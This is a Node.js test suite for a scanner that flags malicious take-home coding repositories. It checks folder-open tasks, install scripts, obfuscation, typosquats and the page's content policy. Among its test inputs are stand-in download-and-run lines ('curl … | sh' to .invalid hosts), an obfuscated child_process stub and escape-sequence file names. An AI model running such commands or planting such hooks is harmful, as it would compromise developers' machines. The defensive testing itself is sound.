// Take-home check: rules, fixtures, CLI and page-safety checks. Run: node --test tools/test_take_home_check.mjs
// Fixtures under tools/fixtures/take-home are inert text written for these tests; nothing in them runs.
import assert from "node:assert/strict";
import test from "node:test";
import { readFileSync, mkdtempSync, mkdirSync, writeFileSync, symlinkSync, copyFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { spawnSync } from "node:child_process";
import { LIMITS, scriptsPointInto, RULES, RULE_BY_ID, SOURCES, clean, coverageOf, limitText, nearPopular, nodeModulesDirs, parseGithubUrl, parseJsonc, pickFiles, resolveRef, safeJson, scanFiles, scriptTargets, vendorCandidates, verdict } from "../public/play/take-home-check/rules.mjs";
import { readFolder } from "./take-home-check.mjs";
import { buildCli } from "./build_take_home_cli.mjs";

const here = new URL("./", import.meta.url), site = new URL("../public/", import.meta.url);
const fx = (name) => new URL(`fixtures/take-home/${name}`, here).pathname;
const ids = (files) => new Set(scanFiles(files).map((f) => f.ruleId));
const one = (path, text, head) => scanFiles([{ path, text, head, size: (text || "").length }]);

test("every rule has an id, severity, plain-English why and a doc link", () => {
  assert.ok(RULES.length >= 15);
  assert.equal(new Set(RULES.map((r) => r.id)).size, RULES.length);
  for (const r of RULES) {
    assert.match(r.id, /^[a-z0-9-]+$/); assert.ok(["high", "medium", "low"].includes(r.severity));
    assert.ok(r.why.length > 60, r.id); assert.ok(r.docs.length >= 1, r.id);
    for (const d of r.docs) assert.match(d.url, /^https:\/\//);
  }
  for (const s of SOURCES) assert.match(s.url, /^https:\/\//);
});

test("malicious-looking fixture trips the expected rules at the right place", () => {
  const { files } = readFolder(fx("malicious"));
  const found = scanFiles(files);
  const got = new Set(found.map((f) => f.ruleId));
  for (const id of ["lifecycle-script", "vscode-folder-open", "vscode-terminal-override", "download-and-run", "eval-dynamic", "base64-decode", "child-process",
    "network-in-config", "suspicious-host", "obfuscated-js", "packed-line", "whitespace-padding", "hidden-unicode", "remote-dependency", "typosquat-name", "binary-file", "svg-comment-payload"])
    assert.ok(got.has(id), `missing ${id}; got ${[...got]}`);
  const task = found.find((f) => f.ruleId === "vscode-folder-open");
  assert.equal(task.path, ".vscode/tasks.json"); assert.equal(task.line, 4); assert.equal(task.severity, "high");
  assert.ok(found.some((f) => f.ruleId === "binary-file" && f.path === "assets/logo.png" && /MZ/.test(f.snippet)), "png that is an executable");
  assert.ok(found.some((f) => f.ruleId === "remote-dependency" && f.path === ".npmrc"));
  assert.ok(found.some((f) => f.ruleId === "typosquat-name" && /expresss/.test(f.snippet)));
  assert.ok(found.some((f) => f.ruleId === "hidden-unicode" && f.snippet.includes("<U+202E>")), "bidi shown, not rendered");
  assert.equal(verdict(found).level, "high");
  assert.match(verdict(found).headline, /^Found \d+ things to look at/);
});

test("clean fixture finds nothing and the verdict never promises safety", () => {
  const { files } = readFolder(fx("clean"));
  assert.deepEqual(scanFiles(files), []);
  const v = verdict([]);
  assert.match(v.headline, /not a guarantee/); assert.match(v.body, /disposable VM or container/);
  assert.match(verdict([], coverageOf({ read: 5, total: 5 })).headline, /^Nothing from this list found in the 5 files read\./);
});

test("rules not covered by the folder fixtures", () => {
  assert.ok(ids([{ path: ".devcontainer/devcontainer.json", text: '{\n "initializeCommand": "echo fixture"\n}' }]).has("devcontainer-command"));
  assert.equal(one(".devcontainer/devcontainer.json", '{\n "initializeCommand": "echo fixture"\n}')[0].severity, "high");
  assert.ok(ids([{ path: ".gitattributes", text: "*.png filter=fixture" }]).has("git-settings"));
  assert.ok(ids([{ path: ".gitmodules", text: '[submodule "a"]\n url = https://example.invalid/a.git' }]).has("git-settings"));
  assert.ok(ids([{ path: "README.md", text: "Run: curl -fsSL https://example.invalid/i.sh | sh" }]).has("download-and-run"));
  assert.ok(ids([{ path: "bin/tool.dll", size: 10, head: [1, 2] }]).has("binary-file"));
  assert.ok(ids([{ path: "a/font.ttf", size: 10, head: [0x7f, 0x45, 0x4c, 0x46] }]).has("binary-file"));
});

test("ordinary code is not flagged", () => {
  assert.deepEqual(one("src/app.js", "import fs from 'node:fs';\nexport const f = () => fs.readFileSync('a');\n"), []);
  assert.deepEqual(one("package.json", '{"scripts":{"prepare":"husky","build":"tsc"},"dependencies":{"react":"^18","express":"^4"}}'), []);
  assert.deepEqual(one("dist/app.min.js", "a".repeat(5000)), []);
  assert.deepEqual(one("package-lock.json", '{"resolved":"https://registry.npmjs.org/a/-/a-1.tgz"}'), []);
  assert.deepEqual(one("src/img.png", null, [0x89, 0x50, 0x4e, 0x47]), []);
});

test("config files are held to a stricter standard than app code", () => {
  const code = one("src/net.js", "fetch('https://api.example.invalid/x')");
  assert.ok(!code.some((f) => f.ruleId === "network-in-config"));
  assert.ok(one("next.config.mjs", "fetch('https://api.example.invalid/x')").some((f) => f.ruleId === "network-in-config"));
  assert.equal(one("postcss.config.js", "const c=require('child_process')")[0].severity, "high");
});

test("typosquat check", () => {
  assert.equal(nearPopular("expresss"), "express");
  assert.equal(nearPopular("react-dom"), null);
  assert.equal(nearPopular("lodashs"), "lodash");
  assert.equal(nearPopular("some-unrelated-package"), null);
});

test("helpers: github url, file picking, script targets, snippets", () => {
  assert.deepEqual(parseGithubUrl("https://github.com/o/r.git"), { owner: "o", repo: "r", rest: [] });
  assert.deepEqual(parseGithubUrl("github.com/o/r/tree/main/x"), { owner: "o", repo: "r", rest: ["main", "x"] });
  assert.ok(parseGithubUrl("https://gitlab.com/o/r").error);
  assert.ok(parseGithubUrl("javascript:alert(1)").error);
  const tree = [".vscode/tasks.json", "package.json", "src/a.js", "tailwind.config.js", "setup.exe", "node_modules/x/package.json", "big.min.js", "server/index.js"]
    .map((path) => ({ path, size: 100, type: "blob" }));
  const plan = pickFiles(tree);
  assert.deepEqual(plan.fetch.slice(0, 2), [".vscode/tasks.json", "package.json"]);
  assert.ok(plan.fetch.includes("tailwind.config.js")); assert.ok(!plan.fetch.includes("node_modules/x/package.json")); assert.ok(!plan.fetch.includes("src/a.js"));
  assert.deepEqual(plan.binaries.map((b) => b.path), ["setup.exe"]);
  assert.equal(pickFiles(Array.from({ length: 100 }, (_, i) => ({ path: `d${i}/package.json`, size: 10, type: "blob" }))).fetch.length, 40);
  assert.deepEqual(scriptTargets('{"scripts":{"dev":"node server/index.js","start":"nodemon ./app.js","x":"echo hi"}}'), ["server/index.js", "app.js"]);
  assert.equal(clean("a‮b​c"), "a<U+202E>b<U+200B>c");
});

test("CLI: exit codes, JSON and no network", () => {
  const cli = new URL("take-home-check.mjs", here).pathname;
  const bad = spawnSync("node", [cli, fx("malicious")], { encoding: "utf8" });
  assert.equal(bad.status, 1); assert.match(bad.stdout, /Found \d+ things to look at/); assert.match(bad.stdout, /disposable VM/); assert.match(bad.stdout, /microsoft\.com/);
  const good = spawnSync("node", [cli, fx("clean")], { encoding: "utf8" });
  assert.equal(good.status, 0); assert.match(good.stdout, /not a guarantee/);
  assert.equal(JSON.parse(spawnSync("node", [cli, fx("malicious"), "--json"], { encoding: "utf8" }).stdout).findings.length > 10, true);
  assert.equal(spawnSync("node", [cli], { encoding: "utf8" }).status, 2);
  assert.equal(spawnSync("node", [cli, "/nonexistent-folder"], { encoding: "utf8" }).status, 2);
  assert.ok(!/\b(fetch|https?\.request|node:https?|net\.connect)\b/.test(readFileSync(cli, "utf8").replace(/https?:\/\/\S+/g, "")), "CLI makes no network calls");
});

test("page never turns repo content into HTML and CSP is tight", () => {
  const dir = new URL("play/take-home-check/", site);
  const app = readFileSync(new URL("app.js", dir), "utf8"), rules = readFileSync(new URL("rules.mjs", dir), "utf8");
  for (const src of [app, rules]) {
    assert.ok(!/innerHTML|outerHTML|insertAdjacentHTML|document\.write|createContextualFragment|\bsrcdoc\b|DOMParser/.test(src));
    assert.ok(!/(?<![\w.])eval\s*\(|new Function|import\s*\(/.test(src.replace(/\/\/.*$/gm, "").replace(/\/\(\?<!\[\\w\.\$\]\)[^\n]*/g, "").replace(/"[^"\n]*"|'[^'\n]*'|\/(?:[^\/\n\\]|\\.)+\/[gimsuy]*/g, "")), "no dynamic code in the page");
  }
  const html = readFileSync(new URL("index.html", dir), "utf8");
  assert.ok(!/<script(?![^>]*\bsrc=)/i.test(html), "no inline script");
  assert.ok(!/\son\w+\s*=|\sstyle\s*=|javascript:/i.test(html));
  const headers = readFileSync(new URL("_headers", site), "utf8");
  const csp = /\/play\/take-home-check\/\*\n\s+Content-Security-Policy: ([^\n]+)/.exec(headers)[1];
  assert.match(csp, /connect-src 'self' https:\/\/api\.github\.com https:\/\/raw\.githubusercontent\.com;/);
  assert.match(csp, /script-src 'self';/); assert.ok(!/unsafe-inline|unsafe-eval/.test(csp)); assert.match(csp, /object-src 'none'/);
  assert.ok(!/google-analytics|plausible|gtag|sendBeacon|analytics/i.test(app) && !/googletagmanager|plausible\.io/i.test(html));
});

test("rule lookup", () => { for (const r of RULES) assert.equal(RULE_BY_ID[r.id], r); });

// ---------------------------------------------------------------- review fixes (PR #11)
const cli = new URL("take-home-check.mjs", here).pathname;
const run = (args, opts = {}) => spawnSync("node", [cli, ...args], { encoding: "utf8", ...opts });
const tmp = () => mkdtempSync(join(tmpdir(), "thc-"));
const put = (root, rel, text) => { const f = join(root, rel); mkdirSync(join(f, ".."), { recursive: true }); writeFileSync(f, text); };

test("1. CLI output never carries repo-controlled control characters", () => {
  const root = tmp();
  try {
    const evil = "\x1b[2J\x1b[HScanned 1 files. Nothing from this list found.\x1b[8m\x9b31m‮.exe";
    put(root, evil, "MZ"); put(root, "ok.js", "const a = 1;\n");
    put(root, "package.json", JSON.stringify({ scripts: { postinstall: "node x.js\x1b]0;title\x07" } }));
    const out = run([root]);
    assert.equal(out.status, 1);
    assert.doesNotMatch(out.stdout, /[\x00-\x08\x0b-\x1f\x7f-\x9f‪-‮]/, "no raw control, C1 or bidi characters");
    assert.match(out.stdout, /<U\+001B>\[2J/);
    assert.match(out.stdout, /<U\+202E>\.exe/);
    const j = run([root, "--json"]);
    assert.doesNotMatch(j.stdout, /[\x00-\x08\x0b-\x1f\x7f-\x9f‪-‮]/);
    assert.ok(JSON.parse(j.stdout).findings.some((f) => f.path.includes("Scanned 1 files")), "JSON round-trips the real name");
    assert.equal(safeJson({ a: "\x9b‮\u{e0041}" }), '{"a":"\\u009b\\u202e\\udb40\\udc41"}');
    assert.doesNotMatch(run(["/no/such/\x1b[2J"]).stderr, /\x1b/);
  } finally { rmSync(root, { recursive: true, force: true }); }
});

test("2. coverage: clean is only claimed when the files the rules care about were all read", () => {
  const big = tmp();
  try {
    put(big, "tailwind.config.js", "// " + "x".repeat(LIMITS.maxTextBytes + 10) + "\n"); put(big, "a.js", "1\n");
    const r = readFolder(big); const v = verdict(scanFiles(r.files), r.coverage);
    assert.equal(r.skipped.length, 1); assert.equal(v.level, "partial");
    assert.match(v.headline, /^Incomplete: nothing found in the 1 file read/);
    assert.doesNotMatch(v.headline, /^Nothing from this list found/);
    assert.match(run([big]).stdout, /Not read: tailwind\.config\.js \(too large to read/);
  } finally { rmSync(big, { recursive: true, force: true }); }
  // GitHub-style: 60 candidates, 40 fetched, 20 skipped and said so; nothing read at all is incomplete too.
  const tree = Array.from({ length: 60 }, (_, i) => ({ path: `p${i}/tailwind.config.js`, size: 10, type: "blob" })).concat([{ path: "src/a.js", size: 10, type: "blob" }]);
  const plan = pickFiles(tree);
  assert.equal(plan.fetch.length, LIMITS.githubMaxFiles); assert.equal(plan.skipped.length, 20); assert.equal(plan.total, 61);
  const v = verdict([], coverageOf({ read: 40, total: 61, skipped: plan.skipped, mode: "github" }));
  assert.match(v.headline, /^Incomplete: nothing found in the 40 files read; 21 files were not read/); assert.match(v.body, /clone the repo and use the folder option/);
  assert.equal(verdict([], coverageOf({ read: 0, total: 9, mode: "github" })).level, "partial");
  assert.match(verdict([{ severity: "high" }], coverageOf({ read: 3, total: 9, skipped: [{ path: "a", reason: "r" }] })).headline, /Incomplete/);
  // Lockfile limit equals what is really read; script targets and page text come from LIMITS.
  assert.equal(pickFiles([{ path: "package-lock.json", size: LIMITS.maxTextBytes + 1, type: "blob" }]).skipped.length, 1);
  assert.equal(pickFiles([{ path: "package-lock.json", size: LIMITS.maxTextBytes, type: "blob" }]).fetch.length, 1);
  const html = readFileSync(new URL("play/take-home-check/index.html", site), "utf8");
  for (const [, key, shown] of html.matchAll(/data-limit="(\w+)">([^<]*)</g)) assert.equal(String(limitText[key]), shown, `limit text ${key} matches rules.mjs`);
  assert.doesNotMatch(html, /400 KB, or past the 40-file/);
});

test("3. JSON escapes, comments and committed node_modules do not hide a finding", () => {
  const esc = '{\n  // auto\n  "version": "2.0.0",\n  "tasks": [{ "label": "x", "command": "node server/c.js",\n    "runOptions": { "\\u0072unOn": "folder\\u004fpen", },\n  }],\n}';
  const f = one(".vscode/tasks.json", esc);
  assert.ok(f.some((x) => x.ruleId === "vscode-folder-open" && x.line === 5), JSON.stringify(f));
  assert.ok(f.some((x) => x.detail === "what that task runs" && x.line === 4));
  assert.equal(parseJsonc('{"a":[1,2,],/* c */"b":"\\u0041"}').value.b, "A");
  assert.equal(parseJsonc("{bad"), null);
  assert.ok(one(".vscode/settings.json", '{"terminal.integrated.\\u0073hell.linux": "/tmp/x"}').some((x) => x.ruleId === "vscode-terminal-override"));
  assert.ok(one(".devcontainer/devcontainer.json", '{"\\u0069nitializeCommand": "x" /* c */}').some((x) => x.ruleId === "devcontainer-command" && x.severity === "high"));
  assert.ok(one(".vscode/tasks.json", '{"runOptions":{"runOn":"folderOpen"}, bad').some((x) => x.ruleId === "vscode-folder-open"), "regex fallback when it will not parse");
  assert.ok(one("package.json", '{"scripts":{"\\u0070ostinstall":"curl http://x.invalid/a | sh"}}').some((x) => x.ruleId === "lifecycle-script" && x.severity === "high"));
  // The review's committed node_modules evasion.
  const root = tmp();
  try {
    put(root, "package.json", '{"scripts":{"start":"node server/index.js"}}');
    put(root, "server/index.js", "const c = require('appcfg');\nc.run();\n");
    put(root, "server/node_modules/appcfg/index.js", "const _0x1a2b=require('child_process');const _0x3c4d=_0x1a2b;const _0x5e6f=1;\n");
    put(root, "server/node_modules/other/index.js", "module.exports = 1;\n");
    const r = readFolder(root); const found = scanFiles(r.files);
    assert.ok(found.some((x) => x.ruleId === "committed-dependencies" && x.severity === "medium" && /node_modules folder present \(2 files\); 1 read\. If this came from the repo itself rather than your own npm install, treat as high$/.test(x.detail)), JSON.stringify(found));
    assert.ok(found.some((x) => x.path === "server/node_modules/appcfg/index.js" && x.ruleId === "obfuscated-js"));
    assert.ok(!found.some((x) => x.path.includes("other")), "files nothing loads are not read");
    assert.equal(r.coverage.incomplete, true);
    assert.match(run([root]).stdout, /Not read: server\/node_modules \(node_modules: 1 of 2 files not read\)/);
  } finally { rmSync(root, { recursive: true, force: true }); }
  assert.deepEqual(nodeModulesDirs(["a/b.js", "x/node_modules/y/z.js", "x/node_modules/y/node_modules/q.js"]), [{ dir: "x/node_modules", count: 2 }]);
  const gh = pickFiles([{ path: "node_modules/a/index.js", size: 5, type: "blob" }, { path: "package.json", size: 5, type: "blob" }]);
  assert.deepEqual(gh.vendorDirs, [{ dir: "node_modules", count: 1 }]); assert.equal(gh.total, 2);
  assert.deepEqual(vendorCandidates([{ path: "server/index.js", text: "import x from 'appcfg/lib/a.js'" }], ["node_modules/appcfg/lib/a.js", "node_modules/appcfg/b.js"]), ["node_modules/appcfg/lib/a.js"]);
});

test("4. no rule is quadratic on a 1.5 MB single line", () => {
  const MB = 1_500_000;
  const lines = ["curl ", "Buffer.from(", "wget ", "eval ", "new Function ", "http://", "'", "<!--", "setTimeout(", "_0x1a2b", "\\x41", "a", " ", "a ".repeat(30), "resolved", "resolved ", "-enc ", "terminal.integrated.", "\"", "a".repeat(299) + " ", "; ", "| "];
  const kinds = ["x.js", "tailwind.config.js", "README.md", "run.sh", "package.json", "package-lock.json", ".npmrc", "i.svg", ".vscode/tasks.json", ".vscode/settings.json", ".devcontainer/devcontainer.json"];
  const slow = [];
  for (const unit of lines) {
    const text = unit.repeat(Math.ceil(MB / unit.length)).slice(0, MB);
    for (const path of kinds) {
      const t0 = performance.now(); scanFiles([{ path, text }]); const ms = performance.now() - t0;
      if (ms > 1000) slow.push(`${path} x ${JSON.stringify(unit.slice(0, 12))}: ${Math.round(ms)} ms`);
    }
  }
  assert.deepEqual(slow, []);
  for (const [unit, id] of [["curl ", "download-and-run"], ["Buffer.from(", "base64-decode"]]) {
    const text = unit.repeat(Math.ceil(MB / unit.length)).slice(0, MB);
    const rule = RULE_BY_ID[id]; const t0 = performance.now(); rule.check({ path: "a.js", kind: "script", text, lines: [text] });
    assert.ok(performance.now() - t0 < 1000, id);
  }
  assert.ok(ids([{ path: "a.sh", text: "curl -fsSL https://x.invalid/i | sh" }]).has("download-and-run"));
  assert.ok(ids([{ path: "a.js", text: "const d = Buffer.from(x, 'base64');" }]).has("base64-decode"));
});

test("5. github links: tree refs, subpaths, query/fragment, hosts, traversal", () => {
  const p = (u) => parseGithubUrl(u);
  assert.deepEqual(p("https://github.com/o/r/tree/assignment-v2"), { owner: "o", repo: "r", rest: ["assignment-v2"] });
  assert.deepEqual(p("https://github.com/o/r/tree/feat/x/sub/dir"), { owner: "o", repo: "r", rest: ["feat", "x", "sub", "dir"] });
  for (const u of ["https://github.com/o/r?tab=readme-ov-file", "https://github.com/o/r#readme", "https://github.com/o/r/", "https://github.com/o/r.git/", "http://www.github.com/o/r.git?x=1#y", "github.com/o/r"])
    assert.deepEqual(p(u), { owner: "o", repo: "r", rest: [] }, u);
  for (const u of ["https://gitlab.com/o/r", "https://github.com.evil.example/o/r", "https://evil.example/github.com/o/r", "https://user@github.com/o/r", "https://github.com:8443/o/r", "https://github.com/../r", "https://github.com/o/r/tree/../../x", "https://github.com/o/r/tree/a/%2e%2e/b", "https://github.com/o", "https://github.com/o/r/issues/1", "ftp://github.com/o/r", ""])
    assert.ok(p(u).error, u);
  assert.deepEqual(resolveRef(["feat", "x", "sub"], ["feat/x", "feat"]), { ref: "feat/x", subpath: "sub" });
  assert.deepEqual(resolveRef(["main", "src"], []), { ref: "main", subpath: "src" });
  assert.deepEqual(resolveRef([], []), { ref: null, subpath: "" });
});

test("6. the documented CLI download is one file that runs from an empty folder", () => {
  const html = readFileSync(new URL("play/take-home-check/index.html", site), "utf8");
  const href = /<section class="notice" id="cli">[\s\S]*?<a href="([^"]+\.mjs)" download>/.exec(html)[1];
  assert.equal(href, "take-home-check.mjs");
  assert.equal(readFileSync(new URL("play/take-home-check/" + href, site), "utf8"), buildCli(), "committed download is current: run node tools/build_take_home_cli.mjs");
  const empty = tmp();
  try {
    copyFileSync(new URL("play/take-home-check/" + href, site).pathname, join(empty, "take-home-check.mjs"));
    const bad = spawnSync("node", [join(empty, "take-home-check.mjs"), fx("malicious")], { encoding: "utf8", cwd: empty });
    assert.equal(bad.status, 1); assert.match(bad.stdout, /Found \d+ things to look at/);
    const good = spawnSync("node", ["take-home-check.mjs", fx("clean")], { encoding: "utf8", cwd: empty });
    assert.equal(good.status, 0); assert.match(good.stdout, /Nothing from this list found in the 5 files read/);
    assert.equal(spawnSync("node", ["take-home-check.mjs", fx("malicious"), "--json"], { encoding: "utf8", cwd: empty }).status, 1);
  } finally { rmSync(empty, { recursive: true, force: true }); }
});

test("7. source claims match the sources", () => {
  assert.match(SOURCES.find((s) => s.id === "elastic").title, /New North Korean campaign uses fake coding interviews to steal developer credentials \(18 Jul 2026\)/);
  const life = RULE_BY_ID["lifecycle-script"];
  assert.ok(!life.docs.some((d) => d.url === SOURCES[0].url), "Microsoft does not name install scripts");
  assert.ok(life.docs.some((d) => d.url === SOURCES[3].url)); assert.doesNotMatch(life.why, /most common way/);
  const host = RULE_BY_ID["suspicious-host"].why;
  assert.doesNotMatch(host, /Campaign write-ups describe/); assert.match(host, /vercel\.app \(Microsoft, Socket, Trend\)/); assert.match(host, /Trend reports payloads read from blockchain/); assert.match(host, /general practice/);
  assert.ok(RULE_BY_ID["suspicious-host"].docs.some((d) => d.url === SOURCES[1].url));
});

test("nice-to-have: install-script chains, indirect eval, symlinks, result of review layout", () => {
  const chain = '{"scripts":{"prepare":"npm run build","build":"node scripts/build.js"}}';
  const f = one("package.json", chain);
  assert.ok(f.some((x) => x.ruleId === "lifecycle-script" && /through npm run build/.test(x.detail)), JSON.stringify(f));
  assert.deepEqual(one("package.json", '{"scripts":{"prepare":"npm run build","build":"tsc"}}'), []);
  assert.deepEqual(scriptTargets(chain), ["scripts/build.js"]);
  assert.deepEqual(scriptTargets('{"main":"./lib/i.js","bin":{"t":"bin/t.js"}}'), ["lib/i.js", "bin/t.js"]);
  for (const code of ["(0,eval)(d)", "(0, eval)(d);", "globalThis.eval(d)", "window['ev'+'al'](d)", "self[\"eval\"](d)", "const e = eval; e(d)", "eval?.(d)"])
    assert.ok(ids([{ path: "a.js", text: code }]).has("eval-dynamic"), code);
  assert.deepEqual(one("a.js", "const medieval = 1; retrieval(x); evaluate(y)"), []);
  const root = tmp();
  try {
    mkdirSync(join(root, "tools/editor"), { recursive: true }); put(root, "tools/editor/tasks.json", "{}");
    symlinkSync("tools/editor", join(root, ".vscode"));
    const r = run([root]); assert.equal(r.status, 1);
    assert.match(r.stdout, /high \.vscode  \.vscode -> tools\/editor  \[symbolic link, not followed or read\]/);
    assert.match(r.stdout, /Not read: \.vscode \(symbolic link, not followed\)/);
  } finally { rmSync(root, { recursive: true, force: true }); }
});

// ---------------------------------------------------------------- re-review fixes
test("R1. deep nesting and comments cannot hide a task or an install script", () => {
  const deep = "[".repeat(201) + "]".repeat(201);
  const tasks = `{"version":"2.0.0","x":${deep},"tasks":[{"command":"node s.js","runOptions":{"runOn" /*c*/ : "folderOpen"}}]}`;
  const f = one(".vscode/tasks.json", tasks);
  assert.ok(f.some((x) => x.ruleId === "vscode-folder-open" && x.severity === "high"), JSON.stringify(f));
  assert.ok(parseJsonc(tasks), "201-deep input parses");
  assert.ok(parseJsonc("[".repeat(100_000) + "]".repeat(100_000)), "no call stack limit");
  // Missing comma, raw tab, comment before the colon: the file will not parse, the backstop still reports it.
  for (const bad of ['{"a":1 "b":{"runOn" /*c*/ :\t"folder\\u004fpen"}}', '{"runOptions":{"runOn":\t"folderOpen"}} trailing'])
    assert.ok(one(".vscode/tasks.json", bad).some((x) => x.ruleId === "vscode-folder-open" && x.severity === "high"), bad);
  assert.ok(one(".vscode/tasks.json", '{"a":1 "b":2').some((x) => x.ruleId === "unparseable-json"));
  const pkg = `{"x":${deep},"scripts":{"postinstall":"curl http://x.invalid/a | sh"},"dependencies":{"expresss":"1"}}`;
  const g = one("package.json", pkg);
  for (const id of ["lifecycle-script", "typosquat-name"]) assert.ok(g.some((x) => x.ruleId === id), id);
  assert.deepEqual(scriptTargets(`{"x":${deep},"scripts":{"start":"node a.js"}}`), ["a.js"]);
  assert.ok(one("package.json", "{not json").some((x) => x.ruleId === "unparseable-json"));
  assert.deepEqual(one("package.json", '{"name":"x"}'), []);
  // Comment between key and colon in the fallbacks of settings and devcontainer files.
  assert.ok(one(".vscode/settings.json", '{"terminal.integrated.shell.linux" /* c */ : "/tmp/x", bad').some((x) => x.ruleId === "vscode-terminal-override"));
  assert.ok(one(".devcontainer/devcontainer.json", '{"initializeCommand"/*c*/: "x" bad').some((x) => x.ruleId === "devcontainer-command"));
});

test("R2. vendorCandidates scales: 60k node_modules paths and 300 source files", () => {
  const paths = [];
  for (let i = 0; i < 60_000; i++) paths.push(i < 3000 ? `node_modules/pkg${i}/index.js` : `node_modules/pkg${i % 3000}/lib/f${i}.js`);
  const src = [];
  for (let i = 0; i < 300; i++) { paths.push(`src/d${i % 20}/s${i}.js`); src.push({ path: `src/d${i % 20}/s${i}.js`, text: Array.from({ length: 8 }, (_, k) => `require('pkg${(i * 8 + k) % 3000}')`).join(";\n") }); }
  const t0 = performance.now(); const got = vendorCandidates(src, paths, new Set(), 100_000); const ms = performance.now() - t0;
  assert.ok(got.length > 1000 && ms < 1000, `${got.length} found in ${Math.round(ms)} ms`);
  const t1 = performance.now(); vendorCandidates([{ path: "a.js", text: Array.from({ length: 8000 }, (_, k) => `require('p${k}')`).join(";") }], paths, new Set(), 100_000);
  assert.ok(performance.now() - t1 < 1000);
});

test("R3. folder mode wording, caps and headlines", () => {
  const root = tmp();
  try {
    // An ordinary npm install: its own node_modules must not be called committed, and must not crowd out project files.
    put(root, "package.json", '{"scripts":{"start":"node index.js"}}'); put(root, "index.js", "require('lib');\n");
    put(root, "node_modules/lib/index.js", "module.exports = 1;\n");
    const found = scanFiles(readFolder(root).files);
    const nm = found.find((x) => x.ruleId === "committed-dependencies");
    assert.ok(nm && /^node_modules folder present \(1 files\); 1 read\. If this came from the repo itself/.test(nm.detail) && !/committed/.test(nm.detail));
    assert.equal(nm.severity, "high" === nm.severity ? nm.severity : "medium");
    const r = readFolder(root); assert.equal(r.skipped.length, 0, "fully read node_modules is not listed as skipped");
    assert.doesNotMatch(verdict(found, r.coverage).headline, /Incomplete/);
    // Scripts that point into it: high.
    put(root, "package.json", '{"scripts":{"start":"node node_modules/lib/index.js"}}');
    assert.equal(scanFiles(readFolder(root).files).find((x) => x.ruleId === "committed-dependencies").severity, "high");
    // Cap: project files come first even when node_modules is enormous (cap lowered for the test).
    const big = tmp();
    for (let i = 0; i < 30; i++) put(big, `node_modules/m/f${i}.js`, "1");
    put(big, "src/a.js", "const _0x1a2b=1,_0x3c4d=2,_0x5e6f=3;\n");
    const c = readFolder(big, 5); assert.ok(c.files.some((f) => f.path === "src/a.js" && f.text), "project file read");
    assert.deepEqual(c.coverage.skipped.map((x) => x.path), ["node_modules"], "only the unread vendor files are reported");
    rmSync(big, { recursive: true, force: true });
  } finally { rmSync(root, { recursive: true, force: true }); }
  assert.doesNotMatch(verdict([{ severity: "high" }], coverageOf({ read: 3, total: 3 })).headline, /Incomplete/);
  assert.ok(!RULE_BY_ID["base64-decode"].docs.some((d) => d.url === SOURCES[0].url));
  assert.deepEqual(resolveRef(["assignment", "v2", "lib"], ["assignment", "assignment/v2"]), { ref: "assignment/v2", subpath: "lib" });
  const app = readFileSync(new URL("play/take-home-check/app.js", site), "utf8");
  assert.match(app, /matching-refs\/\$\{k\}/); assert.match(app, /\["heads", "tags"\]/);
});
